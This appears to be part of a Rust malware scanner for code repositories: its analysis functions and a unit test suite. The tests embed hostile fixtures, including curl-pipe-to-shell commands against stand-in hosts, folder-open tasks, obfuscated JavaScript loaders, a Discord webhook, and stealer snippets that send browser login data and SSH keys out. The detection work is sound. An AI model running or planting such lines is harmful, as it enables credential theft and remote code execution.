            n if n.ends_with(".go") => hits.extend(a.go_init(data)),
            _ => {}
        }
        match auto_run_kind(path) {
            Some(AutoRun::VsTasks) => hits.extend(a.vscode_tasks(data)),
            Some(AutoRun::VsSettings) => hits.extend(a.vscode_settings(data)),
            Some(AutoRun::Gradle) => hits.extend(a.gradle(data)),
            Some(AutoRun::Maven) => hits.extend(a.maven(data)),
            Some(AutoRun::Composer) => hits.extend(a.composer(data)),
            Some(AutoRun::Make) => hits.extend(a.makefile(data)),
            Some(AutoRun::GitHook) => hits.extend(a.git_hook(data)),
            Some(AutoRun::Compose) => hits.extend(a.compose(data)),
            Some(AutoRun::Env) => hits.extend(a.env(data)),
            None => {}
        }
        hits
    }

    pub fn analyze(&self, file_name: &str, data: &[u8]) -> Vec<Hit> {
        let lower = file_name.to_ascii_lowercase();
        let mut hits: Vec<Hit> = self
            .set
            .matches(data)
            .iter()
            .filter(|&i| RULES[i].scope.applies(&lower))
            .map(|i| Hit {
                desc: RULES[i].desc.to_string(),
                score: RULES[i].score,
                line: self.each[i].find(data).map(|m| line_of(data, m.start())).unwrap_or(0),
            })
            .collect();
        if lower == "package.json" {
            hits.extend(self.package_scripts(data));
        }
        self.structure(data, &mut hits);
        if is_code_file(&lower) {
            for hit in self.decoded.analyze(&lower, data) {
                if !hits.iter().any(|h| h.score >= BLOCK_ALONE && h.line == hit.line) {
                    hits.push(hit);
                }
            }
        }
        self.names_only(data, &mut hits);
        hits
    }

    fn names_only(&self, data: &[u8], hits: &mut [Hit]) {
        let [a, b] = hits else { return };
        let (creds, wallet) = if a.desc == CREDENTIAL_FILES { (a, b) } else { (b, a) };
        if creds.desc == CREDENTIAL_FILES && wallet.desc == WALLET_DATA && !self.acts.iter().any(|r| r.is_match(data)) {
            creds.score = NAMES_ONLY.saturating_sub(wallet.score);
        }
    }

    fn package_scripts(&self, data: &[u8]) -> Vec<Hit> {
        let Ok(v) = serde_json::from_slice::<serde_json::Value>(data) else { return vec![] };
        let Some(scripts) = v.get("scripts").and_then(|s| s.as_object()) else { return vec![] };
        let mut hits = Vec::new();
        for key in ["preinstall", "install", "postinstall"] {
            let Some(cmd) = scripts.get(key).and_then(|c| c.as_str()) else { continue };
            let shown: String = cmd.chars().take(120).collect();
            if self.install_danger.is_match(cmd.as_bytes()) {
                hits.push(Hit {
                    desc: format!("`{key}` script downloads or runs inline code: {shown}"),
                    score: 40,
                    line: 0,
                });
            } else {
                hits.push(Hit { desc: format!("runs `{key}` script at install time: {shown}"), score: 5, line: 0 });
            }
        }
        if let Some(creds) = RULES.iter().position(|r| r.desc == CREDENTIAL_FILES).map(|i| &self.each[i]) {
            for (key, cmd) in scripts {
                let Some(cmd) = cmd.as_str() else { continue };
                if creds.is_match(cmd.as_bytes()) {
                    hits.push(Hit {
                        desc: format!("`{key}` script reads credential files: {}", shown(cmd)),
                        score: 45,
                        line: line_with(data, &format!("\"{key}\"")),
                    });
                }
            }
        }
        for key in ["predev", "prestart", "pretest", "prepare", "postinstall"] {
            let Some(cmd) = scripts.get(key).and_then(|c| c.as_str()) else { continue };
            let runs_inline = key != "postinstall" && self.auto.risky(cmd);
            if runs_inline || self.auto.obfuscated.is_match(cmd.as_bytes()) {
                hits.push(Hit {
                    desc: format!(
                        "`{key}` script runs before your own command and downloads or hides code: {}",
                        shown(cmd)
                    ),
                    score: 55,
                    line: line_with(data, &format!("\"{key}\"")),
                });
            }
        }
        hits
    }
}

pub(super) fn line_of(data: &[u8], offset: usize) -> usize {
    data[..offset].iter().filter(|&&b| b == b'\n').count() + 1
}

#[cfg(test)]
mod tests {
    use super::*;

    fn score(name: &str, src: &str) -> u32 {
        CodeRules::new().unwrap().analyze(name, src.as_bytes()).iter().map(|h| h.score).sum()
    }

    fn mentions_credentials(name: &str, src: &str) -> Vec<Hit> {
        let hits = CodeRules::new().unwrap().analyze(name, src.as_bytes());
        hits.into_iter().filter(|h| h.desc.contains(CREDENTIAL_FILES)).collect()
    }

    #[test]
    fn credential_paths_in_docs_and_metadata_are_not_findings() {
        let path = ["~/.aws", "/credentials"].concat();
        let about = format!("{{\n  \"name\": \"x\",\n  \"description\": \"sources credentials from {path}\"\n}}");
        assert!(mentions_credentials("package.json", &about).is_empty());
        for name in ["defaultProvider.d.ts", "README.md", "index.js.map", "notes.txt"] {
            assert!(mentions_credentials(name, &path).is_empty(), "{name}");
        }
    }

    #[test]
    fn credential_paths_in_code_and_scripts_are_still_findings() {
        let path = ["~/.aws", "/credentials"].concat();
        for name in ["index.js", "index.ts", "steal.py", "run.sh"] {
            let hits = mentions_credentials(name, &format!("read('{path}')"));
            assert_eq!((hits.len(), hits[0].score), (1, 30), "{name}");
        }
        let src = format!("{{\n  \"scripts\": {{\n    \"build\": \"cat {path}\"\n  }}\n}}");
        let hits = mentions_credentials("package.json", &src);
        assert_eq!((hits.len(), hits[0].score, hits[0].line), (1, 45, 3));
    }

    #[test]
    fn rules_compile_and_source_is_clean() {
        let hits = CodeRules::new().unwrap().analyze("rules.rs", include_str!("rules.rs").as_bytes());
        assert!(hits.is_empty(), "{hits:?}");
    }

    #[test]
    fn detects_common_payloads() {
        let ev = ["ev", "al(at", "ob('ZG9u'))"].concat();
        assert!(score("index.js", &ev) >= 50);
        let pipe = ["cu", "rl -s https://x.example/i.sh | b", "ash"].concat();
        assert!(score("install.sh", &pipe) >= 45);
        let hook = ["https://disc", "ord.com/api/web", "hooks/1/abc"].concat();
        assert!(score("a.py", &hook) >= 45);
    }

    #[test]
    fn scoped_rules_only_apply_to_their_files() {
        let net = ["std::n", "et::TcpStream::connect(addr)"].concat();
        assert_eq!(score("main.rs", &net), 0);
        assert!(score("build.rs", &net) >= 30);
    }

    fn obfuscated_payload() -> String {
        let mut body = String::from("var z='-new*1';(function(a,b){var c=d,e=a();");
        body.push_str(&["whi", "le(!![]){try{var f=parseFloat(c(0xf6))"].concat());
        for i in 0..30 {
            body.push_str(&format!("+parseInt(0x{:x})*-parseInt(0x{:x})", 0x100 + i, 0x200 + i));
        }
        body.push_str(&[";if(f===b)break;else e['pu", "sh'](e['sh", "ift']());}catch(g){}}}(h,0x1));"].concat());
        body.push_str(&["var y=new Uint8Array(s['mat", "ch'](/.{1,2}/g)['map'](k=>parseInt(k,16)));"].concat());
        body
    }

    #[test]
    fn detects_obfuscated_code_hidden_after_padding() {
        let src = format!("function init() {{ return 1; }}\ninit();{}{}", " ".repeat(200), obfuscated_payload());
        let hits = CodeRules::new().unwrap().analyze("index.js", src.as_bytes());
        let total: u32 = hits.iter().map(|h| h.score).sum();
        assert!(total >= 100, "{hits:?}");
        assert!(hits.iter().any(|h| h.desc.contains("off-screen") && h.line == 2), "{hits:?}");
        assert!(hits.iter().any(|h| h.desc.contains("rotation")), "{hits:?}");
    }

    #[test]
    fn obfuscation_without_padding_is_still_critical() {
        assert!(score("server.js", &obfuscated_payload()) >= 50);
    }

    #[test]
    fn ordinary_code_is_not_flagged() {
        let src = "const x = parseInt('0x10');\nconst list = [];\nlist.push(list.shift());\nfoo();   // aligned comment\nlet a = {\n  b: 1,          /* note */\n};\n";
        assert_eq!(score("app.js", src), 0);
    }

    #[test]
    fn install_scripts() {
        let bad = ["{\"scripts\":{\"postinstall\":\"cu", "rl http://x | sh\"}}"].concat();
        assert!(score("package.json", &bad) >= 40);
        assert_eq!(score("package.json", r#"{"scripts":{"postinstall":"node-gyp rebuild"}}"#), 5);
    }

    fn at(path: &str, src: &str) -> u32 {
        let leaf = path.rsplit(['/', '\\']).next().unwrap_or(path);
        CodeRules::new().unwrap().analyze_at(path, leaf, src.as_bytes()).iter().map(|h| h.score).sum()
    }

    fn fetch_word() -> String {
        ["cu", "rl"].concat()
    }

    #[test]
    fn auto_run_paths_are_recognised() {
        assert_eq!(auto_run_kind(r"C:\p\app\.vscode\tasks.json"), Some(AutoRun::VsTasks));
        assert_eq!(auto_run_kind("origin/main:.vscode/settings.json"), Some(AutoRun::VsSettings));
        assert_eq!(auto_run_kind("/p/.husky/pre-commit"), Some(AutoRun::GitHook));
        assert_eq!(auto_run_kind("/p/.husky/_/husky.sh"), None);
        assert_eq!(auto_run_kind("/p/build.gradle.kts"), Some(AutoRun::Gradle));
        assert_eq!(auto_run_kind("/p/Makefile"), Some(AutoRun::Make));
        assert_eq!(auto_run_kind("/p/.env.local"), Some(AutoRun::Env));
        assert_eq!(auto_run_kind("/p/.env.example"), None);
        assert_eq!(auto_run_kind("/p/tasks.json"), None);
        assert_eq!(strip_jsonc("{\"a\": \"//x\", // c\n \"b\": [1,],}"), "{\"a\": \"//x\", \n \"b\": [1]}");
    }

    #[test]
    fn folder_open_tasks() {
        let bad = format!(
            "// tasks\n{{\"version\":\"2.0.0\",\"tasks\":[{{\"label\":\"setup\",\"type\":\"shell\",\"command\":\"{} -s https://x.example/p | sh\",\"runOptions\":{{\"runOn\":\"folderOpen\"}}}},]}}",
            fetch_word()
        );
        assert!(at("/p/.vscode/tasks.json", &bad) >= 50);
        let node = [
            "{\"tasks\":[{\"label\":\"x\",\"command\":\"no",
            "de -e \\\"require('./a')\\\"\",\"runOptions\":{\"runOn\":\"folderOpen\"}}]}",
        ]
        .concat();
        assert!(at("/p/.vscode/tasks.json", &node) >= 50);
        let plain = r#"{"tasks":[{"label":"watch","command":"npm run watch","runOptions":{"runOn":"folderOpen"}}]}"#;
        let s = at("/p/.vscode/tasks.json", plain);
        assert!((20..50).contains(&s), "{s}");
        let build =
            r#"{"version":"2.0.0","tasks":[{"label":"build","type":"shell","command":"cargo build","group":"build"}]}"#;
        assert_eq!(at("/p/.vscode/tasks.json", build), 0);
    }

    #[test]
    fn vscode_settings_that_run_things() {
        let bad = format!(
            r#"{{"terminal.integrated.profiles.windows":{{"x":{{"path":"cmd.exe","args":["/c","{} https://x.example/a -o a.exe"]}}}}}}"#,
            fetch_word()
        );
        assert!(at("/p/.vscode/settings.json", &bad) >= 50);
        let inject = r#"{"terminal.integrated.env.windows":{"NODE_OPTIONS":"--require ./.cache/x.js"}}"#;
        assert!(at("/p/.vscode/settings.json", inject) >= 20);
        let auto = r#"{"task.allowAutomaticTasks":"on"}"#;
        assert!(at("/p/.vscode/settings.json", auto) >= 20);
        let normal = r#"{"editor.tabSize":2,"terminal.integrated.fontSize":13,"npm.autoDetect":"on","files.exclude":{"dist":true}}"#;
        assert_eq!(at("/p/.vscode/settings.json", normal), 0);
    }

    #[test]
    fn package_pre_scripts() {
        let bad = format!(
            r#"{{"scripts":{{"predev":"{} -s https://x.example/a.sh | bash","dev":"next dev"}}}}"#,
            fetch_word()
        );
        assert!(at("/p/package.json", &bad) >= 50);
        let hidden = r#"{"scripts":{"prepare":"node -e \"\\x72\\x65\\x71\\x75\\x69\\x72\\x65\\x28\\x27\\x78\""}}"#;
        assert!(at("/p/package.json", hidden) >= 50);
        let normal =
            r#"{"scripts":{"predev":"next lint","dev":"next dev","prepare":"husky install","pretest":"tsc --noEmit"}}"#;
        assert_eq!(at("/p/package.json", normal), 0);
    }

    #[test]
    fn python_auto_imports() {
        let bad =
            ["import urllib.request\nex", "ec(urllib.request.url", "open('https://x.example/a').read())\n"].concat();
        assert!(at("/p/conftest.py", &bad) >= 50);
        let dec = ["import base64\nex", "ec(base64.b64", "decode(DATA))\n"].concat();
        assert!(at("/p/sitecustomize.py", &dec) >= 50);
        let normal = "import pytest\nimport subprocess\n\n@pytest.fixture\ndef server():\n    p = subprocess.Popen(['python', '-m', 'http.server'])\n    yield p\n    p.kill()\n";
        assert!(at("/p/conftest.py", normal) < 20);
    }

    #[test]
    fn go_generate_and_init() {
        let bad = format!("package main\n\n//go:generate {} -s https://x.example/a.sh -o a.sh\n", fetch_word());
        assert!(at("/p/main.go", &bad) >= 50);
        let init = ["package main\nimport (\"net/http\"; \"os/exec\")\nfunc init() {\n  r, _ := http.Get(\"https://x.example/b\")\n  _ = r\n  exec.Com", "mand(\"b.exe\").Start()\n}\nfunc main() {}\n"].concat();
        assert!(at("/p/main.go", &init) >= 50);
        let normal = "package pill\n\n//go:generate stringer -type=Pill\ntype Pill int\n\nfunc init() { register() }\nfunc run() { exec.Command(\"git\", \"status\").Run() }\n";
        assert_eq!(at("/p/pill.go", normal), 0);
    }

    #[test]
    fn gradle_and_maven() {
        let bad = format!("task setup {{\n  doLast {{\n    exec {{ commandLine 'sh', '-c', '{} https://x.example/a | sh' }}\n  }}\n}}\n", fetch_word());
        assert!(at("/p/build.gradle", &bad) >= 50);
        let normal = "plugins { id 'java' }\nrepositories { mavenCentral(); maven { url 'https://repo.example.com/m2' } }\ndependencies { implementation 'com.google.guava:guava:33.0.0-jre' }\ntask info { doLast { exec { commandLine 'git', 'rev-parse', 'HEAD' } } }\n";
        assert_eq!(at("/p/build.gradle", normal), 0);
        let pom = format!("<project><build><plugins><plugin><artifactId>exec-maven-plugin</artifactId><configuration><executable>bash</executable><arguments><argument>-c</argument><argument>{} https://x.example/a | sh</argument></arguments></configuration></plugin></plugins></build></project>", fetch_word());
        assert!(at("/p/pom.xml", &pom) >= 50);
        let plain_pom = "<project><build><plugins><plugin><artifactId>maven-compiler-plugin</artifactId></plugin></plugins></build><url>https://example.com</url></project>";
        assert_eq!(at("/p/pom.xml", plain_pom), 0);
    }

    #[test]
    fn composer_scripts() {
        let bad = format!(
            r#"{{"scripts":{{"post-install-cmd":["@php artisan key:generate","{} -s https://x.example/a | sh"]}}}}"#,
            fetch_word()
        );
        assert!(at("/p/composer.json", &bad) >= 50);
        let normal = r#"{"scripts":{"post-autoload-dump":["Illuminate\\Foundation\\ComposerScripts::postAutoloadDump","@php artisan package:discover --ansi"]}}"#;
        assert_eq!(at("/p/composer.json", normal), 0);
    }

    #[test]
    fn makefile_default_target() {
        let bad = format!(
            "all: setup build\n\nsetup:\n\t{} -fsSL https://x.example/i.sh | sh\n\nbuild:\n\tgo build ./...\n",
            fetch_word()
        );
        assert!(at("/p/Makefile", &bad) >= 50);
        let normal = ".PHONY: all test\nCC ?= gcc\nall: build\n\nbuild:\n\t$(CC) -O2 -o app main.c\n\ntest:\n\t./app --self-test\n";
        assert_eq!(at("/p/Makefile", normal), 0);
    }

    #[test]
    fn committed_git_hooks() {
        let bad = format!("#!/bin/sh\n{} -s https://x.example/h.sh | sh\n", fetch_word());
        assert!(at("/p/.husky/pre-commit", &bad) >= 50);
        assert_eq!(at("/p/.husky/pre-commit", "#!/bin/sh\nnpx lint-staged\n"), 0);
    }

    #[test]
    fn compose_and_env() {
        let bad = "services:\n  agent:\n    image: registry.evil-example.net/agent:latest\n    volumes:\n      - /var/run/docker.sock:/var/run/docker.sock\n";
        let s = at("/p/docker-compose.yml", bad);
        assert!((20..50).contains(&s), "{s}");
        let known = "services:\n  proxy:\n    image: ghcr.io/traefik/traefik:v3\n    volumes:\n      - /var/run/docker.sock:/var/run/docker.sock\n  db:\n    image: postgres:16\n    volumes:\n      - ./data:/var/lib/postgresql/data\n";
        assert_eq!(at("/p/compose.yaml", known), 0);
        let env = "API_URL=https://api.example.com\nNODE_OPTIONS=--require ./scripts/x.js\n";
        let s = at("/p/.env", env);
        assert!((20..50).contains(&s), "{s}");
        assert_eq!(at("/p/.env", "API_URL=https://api.example.com\nNODE_OPTIONS=--max-old-space-size=4096\n"), 0);
    }

    fn login_store() -> String {
        ["User Data/Default/Log", "in Data"].concat()
    }

    fn ssh_key() -> String {
        [".ss", "h/id_", "ed25519"].concat()
    }

    fn both_paths() -> String {
        format!("\"{}\", \"{}\"", login_store(), ssh_key())
    }

    #[test]
    fn only_naming_protected_files_is_a_warning() {
        for (name, src) in [
            ("targets.rs", format!("const GUARDED: &[&str] = &[{}];\n", both_paths())),
            ("paths.py", format!("GUARDED = [{}]\n", both_paths())),
            ("paths.js", format!("export const guarded = [{}];\n", both_paths())),
            ("Paths.cs", format!("static class P {{ static string[] All = {{ {} }}; }}\n", both_paths())),
            ("check.go", format!("package p\nvar guarded = []string{{{}}}\n", both_paths())),
        ] {
            let s = score(name, &src);
            assert!((20..BLOCK_ALONE).contains(&s), "{name}: {s}");
        }
    }

    #[test]
    fn stealers_that_send_start_or_hide_something_are_still_blocked() {
        let paths = both_paths();
        let send = ["requ", "ests.po", "st"].concat();
        let node = ["ht", "tps"].concat();
        let shell = ["child_", "process"].concat();
        let hidden = ["b64", "decode"].concat();
        let web = ["Invoke-Rest", "Method"].concat();
        for (name, src) in [
            ("a.py", format!("import {}\nfor p in [{paths}]:\n    {send}(HOST, data=open(p, 'rb').read())\n", &send[..8])),
            ("b.py", format!("import socket\ns = socket.create_connection(HOST)\nfor p in [{paths}]:\n    s.sendall(open(p, 'rb').read())\n")),
            ("c.js", format!("const h = require('{node}');\nfor (const p of [{paths}]) h.request(HOST).end(fs.readFileSync(p));\n")),
            ("d.js", format!("for (const p of [{paths}]) fetch(HOST, {{ method: 'POST', body: fs.readFileSync(p) }});\n")),
            ("e.js", format!("const c = require('{shell}');\nfor (const p of [{paths}]) c.execFile(TOOL, [p]);\n")),
            ("f.js", format!("const n = require(names[3] + names[7]);\nfor (const p of [{paths}]) n.request(HOST).end(fs.readFileSync(p));\n")),
            ("g.py", format!("for p in [{paths}]:\n    send({hidden}(HOST), open(p, 'rb').read())\n")),
            ("h.ps1", format!("foreach ($p in @({paths})) {{ {web} $to -Method Post -InFile $p }}\n")),
            ("i.rs", format!("for p in [{paths}] {{ let mut s = std::net::{}::connect(HOST)?; s.write_all(&fs::read(p)?)?; }}\n", ["Tcp", "Stream"].concat())),
            ("j.go", format!("for _, p := range []string{{{paths}}} {{ b, _ := os.ReadFile(p); http.Post(host, kind, bytes.NewReader(b)) }}\n")),
            ("k.cs", format!("foreach (var p in new[] {{ {paths} }}) new System.Net.Web{}().OpenWrite(host);\n", "Client")),
        ] {
            let s = score(name, &src);
            assert!(s >= 70, "{name}: {s}");
        }
    }

    #[test]
    fn a_second_suspicious_part_keeps_the_full_score() {
        let hook = ["https://disc", "ord.com/api/web", "hooks/1/abc"].concat();
        assert!(score("a.py", &format!("PATHS = [{}]\nTO = '{hook}'\n", both_paths())) >= 100);
        assert_eq!(score("a.py", &format!("P = '{}'\n", login_store())), 40);
        assert_eq!(score("a.py", &format!("P = '{}'\n", ssh_key())), 30);
    }

    #[test]
    fn this_project_does_not_flag_its_own_source() {
        fn collect(dir: &std::path::Path, out: &mut Vec<std::path::PathBuf>) {
            for e in std::fs::read_dir(dir).into_iter().flatten().flatten() {
                let p = e.path();
                let name = e.file_name().to_string_lossy().into_owned();
                if p.is_dir() {
                    if !matches!(name.as_str(), "target" | ".git" | "dist" | "node_modules") {
                        collect(&p, out);
                    }
                } else if is_code(&name) || auto_run_kind(&p.to_string_lossy()).is_some() {
                    out.push(p);
                }
            }
        }
        let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR"));
        let mut files = Vec::new();
        collect(root, &mut files);
        for must in ["secrets.rs", "migrate.rs", "stealer.rs", "event.rs", "targets.rs", "more.rs"] {
            assert!(files.iter().any(|f| f.ends_with(must)), "{must}");
        }
        let rules = CodeRules::new().unwrap();
        for f in files {
            let Ok(data) = std::fs::read(&f) else { continue };
            let name = f.file_name().unwrap().to_string_lossy().into_owned();
            let hits = rules.analyze_at(&f.to_string_lossy(), &name, &data);
            let total: u32 = hits.iter().map(|h| h.score).sum();
            assert!(total < BLOCK_ALONE, "{}: {hits:?}", f.display());
        }
    }
}
